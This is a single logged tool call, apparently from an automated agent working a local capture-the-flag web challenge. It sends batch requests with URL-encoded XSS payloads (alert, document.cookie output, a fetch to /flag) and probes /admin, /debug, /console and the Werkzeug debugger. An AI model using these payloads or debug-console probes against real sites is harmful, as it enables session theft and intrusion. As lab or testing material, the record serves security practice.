# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 尝试触发Werkzeug调试器、POST方法、检查隐藏路径","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32833","concurrent":5,"https":"auto","keyword":"flag","max-body-size":8192,"paths":"|\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=%22%3B%0aalert%28%27XSS%27%29%3B//\n/page?name=%22%3B%20document.write%28document.cookie%29%3B//\n/static/css/xss/xss6.css\n/api\n/api/v1/flag\n/admin\n/debug\n/console\n/page?name=%22%3B%20fetch%28%27http%3A%2F%2F127.0.0.1%3A32833%2Fflag%27%29.then%28r%3D%3Edocument.title%3Dr.status%29%3B//\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","timeout":10},"identifier":"batch_werkzeug_debug_and_post"}
```

